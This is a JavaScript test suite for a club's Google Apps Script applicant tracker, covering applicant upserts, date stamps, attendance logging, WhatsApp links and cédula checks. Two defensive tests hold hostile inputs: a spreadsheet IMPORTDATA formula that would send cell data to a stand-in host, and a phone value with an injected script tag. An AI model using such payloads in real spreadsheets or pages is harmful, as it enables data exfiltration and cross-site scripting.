const assert = require('assert');
const { mkSheet, mkBook, load, test, AP_HEADERS } = require('./harness');

const H = name => AP_HEADERS.indexOf(name);

function row(fields) {
  const r = new Array(AP_HEADERS.length).fill('');
  Object.keys(fields).forEach(k => { r[H(k)] = fields[k]; });
  return r;
}

function base(applicantRows = [], members = []) {
  return mkBook({
    Aspirantes: mkSheet('Aspirantes', [AP_HEADERS, ...applicantRows]),
    Socios: mkSheet('Socios', [['Nombre', 'Cargo', 'Correo'], ...members]),
  });
}

const gs = load();

/* ---------------- Task 1 ---------------- */

test('new row defaults', () => {
  const b = base();
  const res = gs.upsertApplicant_(b, { name: 'Ana', email: 'ana@x.com', phone: '0991112223', note: 'hola' });
  assert.strictEqual(res.status, 'new');
  const r = b.sheets.Aspirantes.rows[1];
  assert.strictEqual(r[H('Etapa')], 'Voluntario/a');
  assert.strictEqual(r[H('Contacto')], 'Por contactar');
  assert.strictEqual(r[H('Cómo nos conoció')], 'Página web');
  assert.strictEqual(r[H('Correo')], 'ana@x.com');
});

test('existing keeps stage and contact', () => {
  const b = base([row({ Nombre: 'Luis', Correo: 'luis@x.com', Etapa: 'Aspirante', Contacto: 'Respondió', Notas: 'viejo' })]);
  const res = gs.upsertApplicant_(b, { name: 'Luis', email: 'LUIS@x.com', activityId: 'ACT-1', note: 'Inscripción web: X (ACT-1)' });
  assert.strictEqual(res.status, 'updated');
  const r = b.sheets.Aspirantes.rows[1];
  assert.strictEqual(r[H('Etapa')], 'Aspirante');
  assert.strictEqual(r[H('Contacto')], 'Respondió');
  assert.strictEqual(r[H('Actividades inscritas (web)')], 'ACT-1');
  assert.ok(String(r[H('Notas')]).includes('Inscripción web: X (ACT-1)'));
});

test('exact headers', () => {
  // Columnas reordenadas: las automáticas (que también empiezan con "Fecha"/"Contacto") van primero.
  const order = ['Fecha como aspirante', 'Último cambio de contacto', 'Contacto', ...AP_HEADERS.filter(h => !['Fecha como aspirante', 'Último cambio de contacto', 'Contacto'].includes(h))];
  const b = mkBook({ Aspirantes: mkSheet('Aspirantes', [order]), Socios: mkSheet('Socios', [['Nombre', 'Cargo', 'Correo']]) });
  const when = new Date(2026, 11, 1);
  gs.upsertApplicant_(b, { name: 'Eva', email: 'eva@x.com', note: 'n' }, when);
  const r = b.sheets.Aspirantes.rows[1];
  const at = h => r[order.indexOf(h)];
  assert.strictEqual(at('Fecha de contacto'), when);
  assert.strictEqual(at('Fecha como aspirante'), '');
  assert.strictEqual(at('Último cambio de contacto'), '');
  assert.strictEqual(at('Contacto'), 'Por contactar');
});

test('findApplicant_ by phone', () => {
  const b = base([row({ Nombre: 'Pía', Teléfono: '0991234567' })]);
  const hit = gs.findApplicant_(b, { email: 'otro@x.com', phone: '+593 99 123 4567' });
  assert.ok(hit);
  assert.strictEqual(hit.row, 2);
  assert.strictEqual(hit.name, 'Pía');
});

test('member skipped', () => {
  const b = base([], [['Jamil', 'Presidente/a', 'jamil@club.org']]);
  const res = gs.upsertApplicant_(b, { name: 'Jamil', email: 'jamil@club.org', note: 'x' });
  assert.strictEqual(res.status, 'member');
  assert.strictEqual(b.sheets.Aspirantes.rows.length, 1);
});

/* ---------------- Task 2 ---------------- */
const { mkEdit } = require('./harness');

const AT_HEADERS = ['ID actividad', 'Nombre', 'Origen', 'Fecha de registro'];
const INS_HEADERS = ['Fecha de registro', 'ID actividad', 'Actividad', 'Nombre', 'Correo', 'Teléfono', 'Asistió', 'Notas'];
const isToday = v => v instanceof Date && Math.abs(Date.now() - v.getTime()) < 60000;

function world(applicantRows, inscriptionRows = []) {
  const b = mkBook({
    Aspirantes: mkSheet('Aspirantes', [AP_HEADERS, ...applicantRows]),
    Socios: mkSheet('Socios', [['Nombre', 'Cargo', 'Correo']]),
    Asistencia: mkSheet('Asistencia', [AT_HEADERS]),
    Actividades: mkSheet('Actividades', [['ID']]),
  });
  const w = mkBook({ Inscripciones: mkSheet('Inscripciones', [INS_HEADERS, ...inscriptionRows]) });
  const g = load({ SpreadsheetApp: { openById: () => b, getActiveSpreadsheet: () => w } });
  return { b, w, g };
}

test('onBaseEdit contact stamp', () => {
  const { b, g } = world([row({ Nombre: 'A' }), row({ Nombre: 'B', Contacto: 'Mensaje preliminar enviado' })]);
  g.onBaseEdit(mkEdit(b, 'Aspirantes', 3, H('Contacto') + 1));
  const r = b.sheets.Aspirantes.rows;
  assert.ok(isToday(r[2][H('Último cambio de contacto')]));
  assert.strictEqual(r[1][H('Último cambio de contacto')], '');
});

test('onBaseEdit stage stamps once', () => {
  const old = new Date(2026, 0, 1);
  const { b, g } = world([row({ Nombre: 'A', Etapa: 'Aspirante' }), row({ Nombre: 'B', Etapa: 'Aspirante', 'Fecha como aspirante': old }), row({ Nombre: 'C', Etapa: 'Socio/a' })]);
  g.onBaseEdit(mkEdit(b, 'Aspirantes', 2, H('Etapa') + 1, 3, 1));
  const r = b.sheets.Aspirantes.rows;
  assert.ok(isToday(r[1][H('Fecha como aspirante')]));
  assert.strictEqual(r[2][H('Fecha como aspirante')], old);
  assert.ok(isToday(r[3][H('Fecha como socio/a')]));
  assert.strictEqual(r[3][H('Fecha como aspirante')], '');
});

test('onBaseEdit multi-row', () => {
  const { b, g } = world([1, 2, 3].map(i => row({ Nombre: 'P' + i, Contacto: 'Respondió' })));
  g.onBaseEdit(mkEdit(b, 'Aspirantes', 2, H('Contacto') + 1, 3, 1));
  b.sheets.Aspirantes.rows.slice(1).forEach(r => assert.ok(isToday(r[H('Último cambio de contacto')])));
});

test('onBaseEdit other sheet ignored', () => {
  const { b, g } = world([row({ Nombre: 'A', Contacto: 'Respondió' })]);
  const before = JSON.stringify(b.sheets);
  g.onBaseEdit(mkEdit(b, 'Actividades', 2, H('Contacto') + 1));
  assert.strictEqual(JSON.stringify(b.sheets), before);
});

test('registration attended', () => {
  const { b, w, g } = world(
    [row({ Nombre: 'Leonardo Guerrero', Correo: 'leo@x.com', Teléfono: '0983313774' })],
    [[new Date(), 'ACT-2026-12-02', 'Chocolate', 'Leo G.', 'otro@x.com', '983313774', 'Sí', '']]);
  g.onRegistrationEdit(mkEdit(w, 'Inscripciones', 2, 7));
  const at = b.sheets.Asistencia.rows;
  assert.strictEqual(at.length, 2);
  assert.deepStrictEqual(Array.from(at[1].slice(0, 3)), ['ACT-2026-12-02', 'Leonardo Guerrero', 'Web']);
  assert.ok(isToday(at[1][3]));
});

test('registration no duplicate', () => {
  const { b, w, g } = world(
    [row({ Nombre: 'Leo', Correo: 'leo@x.com' })],
    [[new Date(), 'ACT-1', 'X', 'Leo', 'leo@x.com', '', 'Sí', '']]);
  g.onRegistrationEdit(mkEdit(w, 'Inscripciones', 2, 7));
  g.onRegistrationEdit(mkEdit(w, 'Inscripciones', 2, 7));
  assert.strictEqual(b.sheets.Asistencia.rows.length, 2);
});

test('registration unknown person', () => {
  const { b, w, g } = world([], [[new Date(), 'ACT-1', 'X', 'Nadie', 'nadie@x.com', '', 'Sí', '']]);
  g.onRegistrationEdit(mkEdit(w, 'Inscripciones', 2, 7));
  assert.strictEqual(b.sheets.Asistencia.rows.length, 1);
});

/* ---------------- Final review fixes ---------------- */

test('new row lands after last name with checkbox FALSE below', () => {
  const filler = Array.from({ length: 20 }, () => row({ 'En el grupo': false }));
  const b = base([row({ Nombre: 'Ana', Correo: 'ana@x.com' }), ...filler]);
  const res = gs.upsertApplicant_(b, { name: 'Beto', email: 'beto@x.com', note: 'n' });
  assert.strictEqual(res.row, 3);
  assert.strictEqual(b.sheets.Aspirantes.rows[2][H('Nombre')], 'Beto');
  assert.strictEqual(b.sheets.Aspirantes.rows.length, 22);
});

test('formula-looking text is written as text', () => {
  const evil = '=IMPORTDATA("https://x.tld/?"&A1)';
  const { b, w, g } = world(
    [row({ Nombre: evil, Correo: 'e@x.com' })],
    [[new Date(), 'ACT-1', 'X', evil, 'e@x.com', '', 'Sí', '']]);
  g.onRegistrationEdit(mkEdit(w, 'Inscripciones', 2, 7));
  assert.strictEqual(b.sheets.Asistencia.rows[1][1], "'" + evil);
  const b2 = base();
  gs.upsertApplicant_(b2, { name: '+cosa', email: 'c@x.com', note: '=nota' });
  const r = b2.sheets.Aspirantes.rows[1];
  assert.strictEqual(r[H('Nombre')], "'+cosa");
  assert.ok(!/^[=+\-@]/.test(String(r[H('Notas')])));
});

test('onBaseEdit stamps Fecha de contacto on hand-added row', () => {
  const old = new Date(2026, 0, 1);
  const { b, g } = world([row({ Nombre: 'Vieja', 'Fecha de contacto': old }), row({ Nombre: 'A mano' })]);
  g.onBaseEdit(mkEdit(b, 'Aspirantes', 2, H('Nombre') + 1, 2, 1));
  const r = b.sheets.Aspirantes.rows;
  assert.strictEqual(r[1][H('Fecha de contacto')], old);
  assert.ok(isToday(r[2][H('Fecha de contacto')]));
});

test('exact email wins over an earlier phone match', () => {
  const b = base([
    row({ Nombre: 'Hermana', Correo: 'h1@x.com', Teléfono: '0991112223' }),
    row({ Nombre: 'Hermano', Correo: 'h2@x.com', Teléfono: '0995556667' }),
  ]);
  const hit = gs.findApplicant_(b, { email: 'h2@x.com', phone: '0991112223' });
  assert.strictEqual(hit.row, 3);
  assert.strictEqual(hit.name, 'Hermano');
});

test('phone matches when the stored row has no email', () => {
  const b = base([row({ Nombre: 'Sin correo', Teléfono: '991234567' })]);
  const hit = gs.findApplicant_(b, { email: 'nuevo@x.com', phone: '0991234567' });
  assert.ok(hit);
  assert.strictEqual(hit.row, 2);
});

/* ---------------- Columnas calculadas al final ---------------- */

test('new row leaves computed columns at the end untouched', () => {
  const head = [...AP_HEADERS, 'Actividades asistidas', 'Última actividad'];
  const spill = (i) => { const r = new Array(head.length).fill(''); r[head.length - 2] = 'calc' + i; return r; };
  const b = mkBook({
    Aspirantes: mkSheet('Aspirantes', [head, (() => { const r = spill(1); r[1] = 'Ana'; return r; })(), spill(2), spill(3)]),
    Socios: mkSheet('Socios', [['Nombre', 'Cargo', 'Correo']]),
  });
  const res = gs.upsertApplicant_(b, { name: 'Beto', email: 'beto@x.com', note: 'n' });
  assert.strictEqual(res.row, 3);
  const r = b.sheets.Aspirantes.rows[2];
  assert.strictEqual(r[1], 'Beto');
  assert.strictEqual(r[head.length - 2], 'calc2');
});

/* ---------------- Clic en "Escribir" marca el contacto ---------------- */

function waWorld(applicantRows) {
  const seg = [];
  for (let i = 0; i < 5; i++) seg.push(new Array(8).fill(''));
  seg[3][3] = '¡Hola {nombre}! 👋 Soy Jamil.';
  seg[3][7] = 'clave123';
  const b = mkBook({
    Aspirantes: mkSheet('Aspirantes', [AP_HEADERS, ...applicantRows]),
    Socios: mkSheet('Socios', [['Nombre', 'Cargo', 'Correo']]),
    Seguimiento: mkSheet('Seguimiento', seg),
  });
  const w = mkBook({});
  const g = load({
    SpreadsheetApp: { openById: () => b, getActiveSpreadsheet: () => w },
    LockService: { getScriptLock: () => ({ waitLock() {}, tryLock: () => true, releaseLock() {} }) },
    HtmlService: { createHtmlOutput: html => ({ html, setTitle() { return this; }, addMetaTag() { return this; } }) },
  });
  return { b, g };
}

test('wa click marks first message sent and opens WhatsApp with template', () => {
  const { b, g } = waWorld([row({ Nombre: 'Ana Pérez', Correo: 'ana@x.com', Teléfono: '0991112223', Contacto: 'Por contactar' })]);
  const out = g.doGet({ parameter: { action: 'wa', k: 'clave123', m: 'new', e: 'ana@x.com', t: '991112223', n: 'Ana Pérez' } });
  const r = b.sheets.Aspirantes.rows[1];
  assert.strictEqual(r[H('Contacto')], 'Mensaje preliminar enviado');
  assert.ok(isToday(r[H('Último cambio de contacto')]));
  assert.ok(out.html.includes('https://api.whatsapp.com/send?phone=593991112223&amp;text=' + encodeURIComponent('¡Hola Ana Pérez! 👋 Soy Jamil.')));
});

test('wa click with wrong key changes nothing', () => {
  const { b, g } = waWorld([row({ Nombre: 'Ana', Correo: 'ana@x.com', Contacto: 'Por contactar' })]);
  const out = g.doGet({ parameter: { action: 'wa', k: 'mala', m: 'new', e: 'ana@x.com', t: '991112223', n: 'Ana' } });
  assert.strictEqual(b.sheets.Aspirantes.rows[1][H('Contacto')], 'Por contactar');
  assert.ok(!out.html.includes('api.whatsapp.com'));
});

test('wa click again restarts the days without changing Contacto', () => {
  const { b, g } = waWorld([row({ Nombre: 'Ana', Correo: 'ana@x.com', Contacto: 'Mensaje preliminar enviado', 'Último cambio de contacto': new Date(2026, 0, 1) })]);
  const out = g.doGet({ parameter: { action: 'wa', k: 'clave123', m: 'again', e: 'ana@x.com', t: '991112223', n: 'Ana' } });
  const r = b.sheets.Aspirantes.rows[1];
  assert.strictEqual(r[H('Contacto')], 'Mensaje preliminar enviado');
  assert.ok(isToday(r[H('Último cambio de contacto')]));
  assert.ok(out.html.includes('https://api.whatsapp.com/send?phone=593991112223"'));
});

test('wa click never downgrades a later Contacto', () => {
  const { b, g } = waWorld([row({ Nombre: 'Ana', Correo: 'ana@x.com', Contacto: 'Respondió' })]);
  g.doGet({ parameter: { action: 'wa', k: 'clave123', m: 'new', e: 'ana@x.com', t: '991112223', n: 'Ana' } });
  assert.strictEqual(b.sheets.Aspirantes.rows[1][H('Contacto')], 'Respondió');
});

test('wa click rejects a bad phone', () => {
  const { b, g } = waWorld([row({ Nombre: 'Ana', Correo: 'ana@x.com', Contacto: 'Por contactar' })]);
  const out = g.doGet({ parameter: { action: 'wa', k: 'clave123', m: 'new', e: 'ana@x.com', t: '12"><script>', n: 'Ana' } });
  assert.strictEqual(b.sheets.Aspirantes.rows[1][H('Contacto')], 'Por contactar');
  assert.ok(!out.html.includes('<script>alert') && !out.html.includes('12"><script>'));
});

/* ---------------- Botón de WhatsApp en el correo de aviso ---------------- */

test('greeting name uses first name and first surname', () => {
  const { g } = waWorld([]);
  assert.strictEqual(g.greetingName_('Ximena Leonela Jimenez Fierro'), 'Ximena Jimenez');
  assert.strictEqual(g.greetingName_('Adriana PERALTA BARRETO'), 'Adriana Peralta');
  assert.strictEqual(g.greetingName_('  pamela   jara '), 'Pamela Jara');
  assert.strictEqual(g.greetingName_('Karla'), 'Karla');
  assert.strictEqual(g.greetingName_('Elena Paola García Mancilla'), 'Elena García');
});

test('email WhatsApp link for a new applicant goes through the club page', () => {
  const { b, g } = waWorld([]);
  const url = g.emailWaLink_(b, { status: 'new', row: 2 }, { name: 'Ana María Pérez Soto', email: 'ana@x.com', phone: '+593 99 111 2223' });
  assert.ok(url.startsWith('https://script.google.com/macros/s/AKfycbzk9ikQPJpIe__i2_JOohfjR47sA2dJ-EC1ML6xVkSubxE_xsuTGZu3bOxP3xeSRwN_4Q/exec?action=wa&k=clave123&m=new&t=991112223'));
  assert.ok(url.includes('&e=ana%40x.com'));
  assert.ok(url.includes('&n=' + encodeURIComponent('Ana Pérez')));
});

test('email WhatsApp link for someone already in Aspirantes opens a plain chat', () => {
  const { b, g } = waWorld([]);
  const url = g.emailWaLink_(b, { status: 'updated', row: 2 }, { name: 'Ana', email: 'ana@x.com', phone: '0991112223' });
  assert.strictEqual(url, 'https://api.whatsapp.com/send?phone=593991112223');
});

test('email WhatsApp link is empty without a usable phone or applicant row', () => {
  const { b, g } = waWorld([]);
  assert.strictEqual(g.emailWaLink_(b, { status: 'new', row: 2 }, { name: 'Ana', phone: '123' }), '');
  assert.strictEqual(g.emailWaLink_(b, { status: 'member' }, { name: 'Ana', phone: '0991112223' }), '');
  assert.strictEqual(g.emailWaLink_(b, { status: 'error' }, { name: 'Ana', phone: '0991112223' }), '');
});

test('notify sends an html button when given a link', () => {
  const sent = [];
  const g = load({ MailApp: { sendEmail: (to, subject, body, opts) => sent.push({ to, subject, body, opts }) } });
  g.notify_({ 'Correo para avisos': 'club@x.com' }, 'Hola', 'Línea 1\n<b>x</b>', 'p@x.com', 'https://wa.test/?a=1&b=2');
  assert.strictEqual(sent.length, 1);
  assert.ok(sent[0].body.includes('https://wa.test/?a=1&b=2'));
  assert.ok(sent[0].opts.htmlBody.includes('href="https://wa.test/?a=1&amp;b=2"'));
  assert.ok(sent[0].opts.htmlBody.includes('Escribir por WhatsApp'));
  assert.ok(sent[0].opts.htmlBody.includes('&lt;b&gt;x&lt;/b&gt;'));
  assert.strictEqual(sent[0].opts.replyTo, 'p@x.com');
});

test('notify without a link stays plain text', () => {
  const sent = [];
  const g = load({ MailApp: { sendEmail: (to, subject, body, opts) => sent.push({ opts }) } });
  g.notify_({ 'Correo para avisos': 'club@x.com' }, 'Hola', 'Texto');
  assert.strictEqual(sent[0].opts.htmlBody, undefined);
});

/* ---------------- Cédula y edad del formulario de contacto ---------------- */

test('cedulaOk_ accepts a valid Ecuadorian cédula and rejects bad ones', () => {
  assert.strictEqual(gs.cedulaOk_('0926687856'), true);
  assert.strictEqual(gs.cedulaOk_('092668785-6'), true);   // guion se ignora
  assert.strictEqual(gs.cedulaOk_('0926687857'), false);   // dígito verificador
  assert.strictEqual(gs.cedulaOk_('092668785'), false);    // 9 dígitos
  assert.strictEqual(gs.cedulaOk_('9926687856'), false);   // provincia inexistente
  assert.strictEqual(gs.cedulaOk_(''), false);
});

test('new applicant stores cédula as text and keeps the leading zero', () => {
  const b = base();
  gs.upsertApplicant_(b, { name: 'Ana', email: 'ana@x.com', cedula: '0926687856', age: 25 });
  assert.strictEqual(b.sheets.Aspirantes.rows[1][H('Cédula')], "'0926687856");
  assert.strictEqual(b.sheets.Aspirantes.rows[1][H('Edad')], 25);
});

test('cédula is ignored when it is not 10 digits, and never overwrites an existing one', () => {
  const b = base([row({ Nombre: 'Luis', Correo: 'luis@x.com', 'Cédula': '0926687856' })]);
  gs.upsertApplicant_(b, { name: 'Luis', email: 'luis@x.com', cedula: '1710034065' });
  assert.strictEqual(b.sheets.Aspirantes.rows[1][H('Cédula')], '0926687856');
  const b2 = base();
  gs.upsertApplicant_(b2, { name: 'Eva', email: 'eva@x.com', cedula: '12345' });
  assert.strictEqual(b2.sheets.Aspirantes.rows[1][H('Cédula')], '');
});

test('contact_ rejects join/volunteer without a valid age or cédula, before touching any sheet', () => {
  const ok = { name: 'Ana', email: 'ana@x.com', message: 'hola', reason: 'join', age: 25, cedula: '0926687856' };
  const bad = patch => gs.contact_(Object.assign({}, ok, patch));
  assert.strictEqual(bad({ age: 19 }).error, 'invalid');
  assert.strictEqual(bad({ age: 33 }).error, 'invalid');
  assert.strictEqual(bad({ age: '' }).error, 'invalid');
  assert.strictEqual(bad({ cedula: '' }).error, 'invalid');
  assert.strictEqual(bad({ cedula: '0926687857' }).error, 'invalid');
  assert.strictEqual(bad({ reason: 'volunteer', age: 40 }).error, 'invalid');
});
